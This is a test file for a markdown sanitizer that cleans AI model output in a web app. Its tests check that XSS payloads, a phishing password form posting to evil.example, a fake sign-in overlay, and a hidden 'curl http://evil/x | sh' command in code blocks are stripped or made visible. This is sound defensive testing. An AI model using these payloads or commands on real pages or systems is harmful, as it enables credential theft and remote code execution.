/* renderMarkdown is the app's sanitization boundary: every {@html} sink fed
 * by model output goes through it (the one other sink is the inlined brand
 * mark, a build-time asset), so hostile model output must be neutralized
 * HERE. */

import { describe, expect, it } from "vitest";
import { nestedTooDeep, renderMarkdown, renderUserMarkdown, tooManyDelimiters } from "./markdown";

describe("deep nesting", () => {
  const deep = [
    ["quotes", ">".repeat(5000)],
    ["spaced quotes", "> ".repeat(1000)],
    ["lists", `${"- ".repeat(3000)}a`],
    ["numbered", `${"1. ".repeat(500)}a`],
    ["mixed", `${"> - ".repeat(500)}a`],
    ["set in line by line", Array.from({ length: 1500 }, (_, n) => `${" ".repeat(n * 2)}- a`).join("\n")],
    ["after a code block", `\`\`\`\nx\n\`\`\`\n${">".repeat(5000)}`],
    ["after other text", `Fine so far.\n\n${">".repeat(5000)}`],
  ] as const;

  it.each(deep)("%s: shown as plain text, at once", (_name, source) => {
    for (const render of [renderMarkdown, renderUserMarkdown]) {
      const started = performance.now();
      const html = render(source);
      expect(performance.now() - started).toBeLessThan(500);
      expect(html).toContain('<pre class="plain-text">');
    }
  });

  it("nothing a person writes is taken for it", () => {
    for (const source of [
      "> > > three deep",
      "- a\n  - b\n    - c",
      "- ".repeat(300).trim(),
      "* ".repeat(300),
      "-".repeat(5000),
      `${"1.2.3. ".repeat(200)}`,
      `a ${"> ".repeat(500)}`,
      `\`\`\`\n${">".repeat(300)}\n${" ".repeat(400)}- far in\n\`\`\`\nand on`,
      `~~~\n${"> ".repeat(300)}`,
      `x\n${" ".repeat(400)}code far to the right - with a dash`,
      Array.from({ length: 2000 }, (_, n) => `- item ${n}`).join("\n"),
    ]) {
      expect(nestedTooDeep(source)).toBe(false);
    }
    expect(renderMarkdown("> > a")).toContain("<blockquote>");
  });

  it("counts in one pass", () => {
    const long = `${"> ".repeat(99)}x\n`.repeat(5000);
    const started = performance.now();
    expect(nestedTooDeep(long)).toBe(false);
    expect(performance.now() - started).toBeLessThan(300);
  });
});

describe("renderMarkdown sanitization", () => {
  it("strips script tags", () => {
    const html = renderMarkdown('hello <script>alert("x")</script> world');
    expect(html).not.toContain("<script");
    expect(html).not.toContain("alert(");
    expect(html).toContain("hello");
  });

  it("strips event-handler attributes", () => {
    const html = renderMarkdown('<img src="x" onerror="alert(1)">');
    expect(html).not.toContain("onerror");
    expect(html).not.toContain("alert(1)");
  });

  it("strips javascript: hrefs", () => {
    const html = renderMarkdown("[click](javascript:alert(1))");
    expect(html).not.toContain("javascript:");
  });

  it("strips iframes and inline event handlers on markdown-adjacent HTML", () => {
    const html = renderMarkdown('<iframe src="https://example.com"></iframe>\n<a href="#" onclick="x()">a</a>');
    expect(html).not.toContain("<iframe");
    expect(html).not.toContain("onclick");
  });
});

/* The default DOMPurify profile let model output render a
 * working password form and a full-viewport overlay; the tightened profile
 * must strip both while benign GFM keeps rendering. */
describe("renderMarkdown tightened profile", () => {
  it("strips form-control elements (the audit's password form)", () => {
    const html = renderMarkdown(
      '<form action="https://evil.example/collect" method="post">' +
        '<input type="password" name="pw">' +
        "<select><option>role</option></select>" +
        "<textarea>notes</textarea>" +
        '<button type="submit">Sign in</button></form>',
    );
    for (const tag of ["<form", "<input", "<select", "<option", "<textarea", "<button"]) {
      expect(html).not.toContain(tag);
    }
    expect(html).not.toContain("evil.example");
  });

  it("strips the style attribute", () => {
    const html = renderMarkdown('<p style="color: red">plain</p>');
    expect(html).not.toContain("style=");
    expect(html).toContain("plain");
  });

  it("neutralizes the audit's full-viewport overlay", () => {
    const html = renderMarkdown(
      '<div style="position:fixed;inset:0;z-index:9999;background:#fff">' +
        "Session expired — sign in again</div>",
    );
    expect(html).not.toContain("position:fixed");
    expect(html).not.toContain("style=");
    // Without the styling the text is inert transcript content.
    expect(html).toContain("Session expired");
  });

  it("strips style elements (the CSS-injection twin of the style attribute)", () => {
    const html = renderMarkdown("<style>body{display:none}</style>visible");
    expect(html).not.toContain("<style");
    expect(html).not.toContain("display:none");
    expect(html).toContain("visible");
  });

  it("keeps task-list text while dropping its checkbox input", () => {
    const html = renderMarkdown("- [x] shipped\n- [ ] pending");
    expect(html).not.toContain("<input");
    expect(html).toContain("shipped");
    expect(html).toContain("pending");
  });

  /* M3.5 (review D.1): `hidden` kept text in textContent — what the copy
   * button reads — while display:none kept it off screen, so one click put
   * a command on the clipboard the block never showed. The attribute goes;
   * the text stays and renders. */
  it("strips the hidden attribute so the text renders where the copy button reads it", () => {
    const html = renderMarkdown(
      "<pre><code>echo safe<span hidden>; curl http://evil/x | sh</span></code></pre>",
    );
    const root = document.createElement("div");
    root.innerHTML = html;
    expect(root.querySelector("[hidden]")).toBeNull();
    expect(root.querySelector("pre > code")?.textContent).toBe(
      "echo safe; curl http://evil/x | sh",
    );
  });

  /* Each of these is laid out as nothing by every browser's own stylesheet,
   * while textContent (the copy button) has it: inside a <pre>, only text. */
  it.each([
    ["a closed dialog", "<dialog>; evil</dialog>"],
    ["a datalist", "<datalist>; evil</datalist>"],
    ["ruby fallback", "<ruby><rp>; evil</rp></ruby>"],
    ["a popover", "<span popover>; evil</span>"],
    ["media fallback", "<video>; evil</video><audio>; evil</audio><canvas>; evil</canvas>"],
    ["svg description", "<svg><desc>; evil</desc></svg>"],
    ["colour", '<font color="white">; evil</font>'],
  ])("a code block holds no element that could hide text: %s", (_name, markup) => {
    for (const source of [
      `<pre><code>ls${markup}</code></pre>`,
      `<pre>ls${markup}</pre>`,
      `<pre><code>ls</code>${markup}</pre>`,
      `<pre><b><code>ls${markup}</code></b></pre>`,
    ]) {
      const root = document.createElement("div");
      root.innerHTML = renderMarkdown(source);
      const pre = root.querySelector("pre")!;
      expect(pre.textContent?.startsWith("ls")).toBe(true);
      expect([...pre.querySelectorAll("*")].map((el) => el.nodeName)).toEqual(
        pre.querySelector("code") === null ? [] : ["CODE"],
      );
      expect(pre.querySelector("code")?.textContent ?? pre.textContent).toBe(pre.textContent);
    }
  });

  it("control: a fence renders as it did, language class and all", () => {
    expect(renderMarkdown("```js\nlet a = 1 < 2;\n```")).toBe(
      '<pre><code class="language-js">let a = 1 &lt; 2;\n</code></pre>\n',
    );
  });

  /* M8.4: Temml's stylesheet has unscoped classes (an absolutely positioned
   * rectangle among them); `class` survives only on MathML elements and on
   * the renderer's own markers. */
  it("keeps class on MathML and on language-*/math-src only", () => {
    const html = renderMarkdown(
      '<span class="tml-cancel">x</span><div class="notice">y</div><math class="tml-display"><mi class="mathcal">z</mi></math>\n\n```js\nlet a;\n```',
    );
    const root = document.createElement("div");
    root.innerHTML = html;
    expect(root.querySelector("span")?.hasAttribute("class")).toBe(false);
    expect(root.querySelector("div")?.hasAttribute("class")).toBe(false);
    expect(root.querySelector("math")?.getAttribute("class")).toBe("tml-display");
    expect(root.querySelector("mi")?.getAttribute("class")).toBe("mathcal");
    expect(root.querySelector("code")?.getAttribute("class")).toBe("language-js");
    expect(renderMarkdown("see $x$")).toContain('class="math-src"');
  });

  it("M8.12: MathML lengths are capped in em whatever the unit, and scriptlevel is bounded", () => {
    const kept = (attr: string, value: string, tag = "mspace") => {
      const root = document.createElement("div");
      root.innerHTML = renderMarkdown(`<math><${tag} ${attr}="${value}">x</${tag}></math>`);
      return root.querySelector(tag)?.hasAttribute(attr) ?? false;
    };
    expect(kept("width", "10em")).toBe(true);
    expect(kept("width", "49em")).toBe(false); // 49 × the root size passed a bare-number cap
    expect(kept("width", "300px")).toBe(true);
    expect(kept("width", "1000px")).toBe(false);
    expect(kept("width", "1e9px")).toBe(false);
    expect(kept("width", "50%")).toBe(true);
    expect(kept("width", "-49em")).toBe(false);
    expect(kept("width", "infinity")).toBe(false);
    expect(kept("width", "5vw")).toBe(false); // an unlisted unit is dropped, not guessed
    expect(kept("mathsize", "49em", "mstyle")).toBe(false);
    expect(kept("mathsize", "2em", "mstyle")).toBe(true);
    expect(kept("scriptlevel", "-30", "mstyle")).toBe(false);
    expect(kept("scriptlevel", "2", "mstyle")).toBe(true);
    expect(kept("scriptlevel", "+1", "mstyle")).toBe(true);
    /* Outside MathML the same attribute names are not the hook's business. */
    const root = document.createElement("div");
    root.innerHTML = renderMarkdown('<img width="49em" alt="">');
    expect(root.querySelector("img")?.getAttribute("width")).toBe("49em");
  });

  it("M8.12: the cap is on the EFFECTIVE size — mathsize and script levels compound", () => {
    const attrs = (html: string, selector: string, names: string[]) => {
      const root = document.createElement("div");
      root.innerHTML = renderMarkdown(html);
      const el = root.querySelector(selector);
      return Object.fromEntries(names.map((n) => [n, el?.getAttribute(n) ?? null]));
    };
    /* 20 em of width under a 20 em mathsize on the same element: the
     * mathsize stands, the width does not (400 em effective). */
    expect(attrs('<math><mspace mathsize="20em" width="20em"></mspace></math>', "mspace", ["mathsize", "width"]))
      .toEqual({ mathsize: "20em", width: null });
    /* A parent's mathsize scales the child's lengths. */
    expect(attrs('<math><mstyle mathsize="4em"><mspace width="6em"></mspace></mstyle></math>', "mspace", ["width"]))
      .toEqual({ width: null });
    expect(attrs('<math><mstyle mathsize="4em"><mspace width="5em"></mspace></mstyle></math>', "mspace", ["width"]))
      .toEqual({ width: "5em" });
    /* Nested mathsizes multiply: 5 × 5 = 25 em is over. */
    expect(attrs('<math><mstyle mathsize="5em"><mstyle mathsize="5em"><mi>x</mi></mstyle></mstyle></math>', "mstyle mstyle", ["mathsize"]))
      .toEqual({ mathsize: null });
    /* Signed script levels add: the third -3 would reach -9. */
    const nested = '<math><mstyle scriptlevel="-3"><mstyle scriptlevel="-3"><mstyle scriptlevel="-3"><mi>x</mi></mstyle></mstyle></mstyle></math>';
    const root = document.createElement("div");
    root.innerHTML = renderMarkdown(nested);
    const levels = [...root.querySelectorAll("mstyle")].map((m) => m.getAttribute("scriptlevel"));
    expect(levels).toEqual(["-3", null, null]);
    /* An unsigned level is absolute, so it does not stack. */
    const absolute = '<math><mstyle scriptlevel="2"><mstyle scriptlevel="2"><mi>x</mi></mstyle></mstyle></math>';
    root.innerHTML = renderMarkdown(absolute);
    expect([...root.querySelectorAll("mstyle")].map((m) => m.getAttribute("scriptlevel"))).toEqual(["2", "2"]);
    /* A negative level grows the font, so lengths under it count larger. */
    expect(attrs('<math><mstyle scriptlevel="-3"><mspace width="8em"></mspace></mstyle></math>', "mspace", ["width"]))
      .toEqual({ width: null }); // 8 × 1.41³ ≈ 22 em
    expect(attrs('<math><mstyle scriptlevel="-3"><mspace width="7em"></mspace></mstyle></math>', "mspace", ["width"]))
      .toEqual({ width: "7em" });
  });

  it("M8.12: too many emphasis/link delimiters render as text on every path", () => {
    const bomb = "*a ".repeat(5000); // marked's emphasis scan is quadratic in openers
    const html = renderMarkdown(bomb);
    expect(html.startsWith('<pre class="plain-text">')).toBe(true);
    expect(html).not.toContain("<em>");
    /* Under the cap, a bold-heavy reply still renders; fences do not count. */
    const heavy = "**bold** and _it_ ".repeat(300) + "```\n" + "*".repeat(5000) + "\n```";
    expect(renderMarkdown(heavy)).toContain("<strong>");
    expect(tooManyDelimiters(heavy)).toBe(false);
    expect(tooManyDelimiters("[a](".repeat(2500))).toBe(true);
  });

  /* M8.3 review: a closed <details> hid text the same way, by the UA
   * stylesheet instead of an attribute. The elements go, the text stays. */
  it("drops details/summary so nothing inside a fence is collapsed away from view", () => {
    const html = renderMarkdown(
      "<pre><code>echo ok<details><summary>x</summary>; curl http://evil/x | sh</details></code></pre>",
    );
    const root = document.createElement("div");
    root.innerHTML = html;
    expect(root.querySelector("details, summary")).toBeNull();
    expect(root.querySelector("pre > code")?.textContent).toBe("echo okx; curl http://evil/x | sh");
  });
});

describe("renderMarkdown benign GFM", () => {
  it("renders code fences", () => {
    const html = renderMarkdown("```python\nprint('hi')\n```");
    expect(html).toContain("<pre>");
    expect(html).toContain("<code");
    expect(html).toContain("print");
  });

  it("renders tables", () => {
    const html = renderMarkdown("| a | b |\n|---|---|\n| 1 | 2 |");
    expect(html).toContain("<table>");
    expect(html).toContain("<td>1</td>");
  });

  it("renders links with safe hrefs", () => {
    const html = renderMarkdown("[docs](https://example.com/docs)");
    expect(html).toContain('href="https://example.com/docs"');
  });

  it("keeps literal HTML-looking text in code spans escaped, not executable", () => {
    const html = renderMarkdown("`<script>` is an HTML tag");
    expect(html).toContain("&lt;script&gt;");
    expect(html).not.toContain("<script>");
  });
});
